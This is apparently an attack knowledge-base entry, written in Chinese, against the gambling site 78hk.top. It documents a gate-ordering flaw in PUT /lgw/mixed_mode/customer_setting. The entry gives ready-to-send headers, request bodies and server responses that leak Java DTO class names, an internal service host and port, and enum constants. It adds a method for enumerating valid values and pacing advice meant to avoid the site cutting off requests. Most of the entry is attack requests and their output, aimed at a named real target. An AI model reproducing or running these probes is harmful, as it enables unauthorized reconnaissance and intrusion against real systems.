# 78hk.top PUT /lgw/mixed_mode/customer_setting：会话门序缺陷 + DTO/内网拓扑泄露

## 一、适用条件

- TCG 系博彩站群的 `/lgw`（LGS 网关）写面，`Merchant` 头做租户路由。
- **零账号**即可触发第一档（不需要 Authorization，头整字段删除）；
  第二档（内网 host:port）与第三档（枚举名）需一个该站**自有**会员的裸 token。
- 单线程、间隔 ≥1.35s，`curl -s --noproxy '*' -4 -k`。
- 目标为主站同源 `/lgw` 前缀，不需要另找 api_domain。

## 二、固定头族

```
Merchant: <merchant>          # 前端硬编码租户标识，公开可得
Device: web
Language: CN
Content-Type: application/json;charset=UTF-8
Origin: https://<target>
Referer: https://<target>/
Authorization: <裸token>       # 仅第二/三档需要；不加 Bearer
```

会话准备（第二档起）：`POST /wps/session/login` 取 `value.token`（裸 token）→
`POST /lgw/sessions {"token":"<裸token>","merchant":"<merchant>"}` → 200/0B。

## 三、门序实测（三档，缺一不可）

| # | 请求 | 回显 | 判读 |
|---|---|---|---|
| 1 | `PUT /lgw/mixed_mode/customer_setting`，**无 Authorization**，体 `{}` | `HTTP 400`，217B，**裸 Jackson 原文**（无 errorCode 包装）：`Can not deserialize instance of java.util.ArrayList out of START_OBJECT token  at [Source: com.tcg.gateway.controller.core.filter.wrapper.RequestStreamWrapper$ResettableServletInputStream@...; line: 1, column: 1]` | 绑定发生在**会话门之前**；顶层请求体类型 = `java.util.ArrayList` |
| 2 | `GET /lgw/mixed_mode/customer_setting?prizeMode=Elott`，无 Authorization | `401 / 81B CUSTOMER_NOT_LOGIN` | 读面会话门真实存在（排除"整站无门"） |
| 3 | `PUT` 同端点，**去掉 Merchant 头** | `500 / 124B NOT_FOUND_MERCHANT_IN_HEADER` | 租户门先于绑定 |

⇒ 本族写面门序 = **Merchant 门 → Jackson 绑定 → 会话门**。
（与 `/wps/transaction/withdraw` 族「绑定先于会话门」形态不同源，属另一条写面。）

## 四、漏洞本体

### 4.1 零凭据 DTO 测绘

只需 `PUT` + 合法 `Merchant` 头 + 任意类型错体（如 `{}`），无需任何凭据，
即可让服务端回吐：
- 顶层 DTO 具体类型：`java.util.ArrayList`
- 容器包装类全限定名：`com.tcg.gateway.controller.core.filter.wrapper.RequestStreamWrapper$ResettableServletInputStream`
- 按同样方式换体可继续做字段级 oracle（本族其它端点会回 `BehaviorRequestWrapper$1` 等）。

### 4.2 内网 host:port 泄露

带合法会话，体 `[{"playId":99999}]`：

```http
PUT /lgw/mixed_mode/customer_setting HTTP/2
Host: <target>
Merchant: <merchant>
Device: web
Language: CN
Content-Type: application/json;charset=UTF-8
Authorization: <裸token>

[{"playId":99999}]
```

→ `HTTP 500`，186B：

```json
{"success":false,"errorCode":"UNKNOWN_ERROR","message":"PUT http://TCG-LOTT-STATISTICS:7001/lott-statistics/.../mixed_mode returned a response status of 500 Internal Server Error"}
```

泄露：内部服务名 `TCG-LOTT-STATISTICS`、内部端口 `7001`、内部服务前缀与方法名。

### 4.3 枚举类泄露

```
GET /lgw/mixed_mode/customer_setting?prizeMode=REAL
Authorization: <裸token>
```

→ `500 / 146B`：`java.lang.IllegalArgumentException: No enum constant com.tcg.lgs.constant.PrizeMode.REAL`

⇒ 用错误常量名可逐值枚举该枚举的全部合法模式（把非法值替换为候选值，看哪一档不再报错）。

## 五、影响边界（定 low 的依据，必须复测）

- 写后 `GET ?prizeMode=Elott` 回读仍 `{"customerId":<cid>,"details":[]}`，md5 与写前逐字节同构；
- `GET /wps/v2/wallets/balance` 双口径余额全程 0 无变化；
- `PUT []` → `200/0B` 属空转。

因此本条是「资金相关写面的**门序缺陷 + DTO/内网拓扑泄露**」，
**不是**模式可自改，更不是欠款下注前置成立。

## 六、与既有条目的关系

- **kb#587**（兄弟目标 88tvb.win）已记录 `PUT /lgw/mixed_mode/customer_setting` 体 `[{"playId":<int>}]` 触发
  `http://TCG-LOTT-STATISTICS:7001/lott-statistics/.../mixed_mode`，并判定 host:port 硬编码、不可 SSRF；
  本条新增的是**另一目标的零凭据门序面**（#587 全部请求带会员会话）+ `PrizeMode` 枚举泄露 + Merchant 门对照。
- **kb#753 / #725 / #618 / #698 / #778** 是 `/wps`、`/lgw/crowdfunding`、`/wps/v2/...` 等其它端点的同族
  Jackson 裸异常；本条端点为 `mixed_mode`，门序形态与 withdraw 族不同源，不重复。

## 七、失败时的常见原因

1. `PUT` 无 Authorization 回 `401 CUSTOMER_NOT_LOGIN` → 该实例已修复门序（会话门前置），本条不成立。
2. 400 回显无 `java.util.ArrayList` / `RequestStreamWrapper` → Jackson 异常已被统一包装（只剩通用 errorCode）。
3. `PUT` 去 Merchant 回 401/其它 → 租户门顺序不同，需重新标定门序，不能直接套本条。
4. `GET ?prizeMode=<非法值>` 不再回枚举名 → 已做统一错误包装。
5. 200/0B：`PUT []` 是空转，不能当作"已写入"。
6. 多线程/过快：该站会掐断，必须单线程 ≥1.35s。

## 八、证伪条件

- `PUT` 无 Authorization 返回 401（而非裸 Jackson 原文）；或
- 回显不含 `java.util.ArrayList` / `RequestStreamWrapper` / `BehaviorRequestWrapper` 类名；或
- `PUT [{"playId":N}]` 不回 `TCG-LOTT-STATISTICS:7001` 内部 URL；或
- 写后 GET 回读 `details` 出现非空条目 / 余额发生变化。

以上任一成立，本条结论即失效。